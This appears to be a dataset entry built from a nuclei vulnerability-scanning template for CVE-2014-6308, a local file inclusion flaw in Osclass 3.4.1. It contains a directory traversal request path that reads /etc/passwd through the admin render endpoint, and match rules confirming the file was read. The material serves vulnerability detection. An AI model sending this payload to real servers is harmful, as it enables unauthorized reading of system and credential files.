# Slot: 8dcb440ac4ecefc9
## Domain
security/nuclei/medium

## Invariant
Osclass Security Advisory 3.4.1 - Local File Inclusion

## Context
tags: cve2014, cve, lfi, packetstorm, osclass, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2014/CVE-2014-6308.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/osclass/oc-admin/index.php?page=appearance&action=render&file=../../../../../../../../../../etc/passwd']

## Gate
- regex part=body values=['root:.*:0:0:'] cond=or
- status part=body values=[200] cond=or

## Embedding
694B8iTpAwLw+w/9DgEFBPwJBfcO/BkA/gz+4/3FDvz0/wkF9gIDHQwJ+ADu7wj7BfoT+PEI+/IMB/QG+gDMFgEM+fv6AfcOBioLEgz7/enpBQro/gP9CRLz+/Ea+PgEFPzlf+jz9A8j+/3x+/4K/v/vBvP/Af4OBfwQ/A//Cx4SF/ME9/QJAvj5C+4DBPj8ARHnIPjm/xDdBf0KFBT0CgLz+S7x2vkbB/D0ABH99vn4D/gK8ATw//sB9PsECeD+9e8G8QnwB+gmIQoM1Pb97vz+9f4I/ewG+A8Y7vAH9JL///Pt7AID6/YlDfflCAgU+fEPAfzi/gP5LwMY7gUMEOUDAgMbCRQHBQPiBvAI/Qz2+ggHCRXz8P4KCgsCAuwL+fv0F+8DHQPyAAwGCgkEFAgJBf0J+wMbBQD3+AMWDJ/3JBf0/RHu5gEJBfj7/w8Z+Bb0+gQ+BQQE/BjyAgT++wf/CREDBvH1Btf59+kG6w7wEf/vBhwNCvD2DB70EBnl

## Metadata
- source: marked
- severity: medium
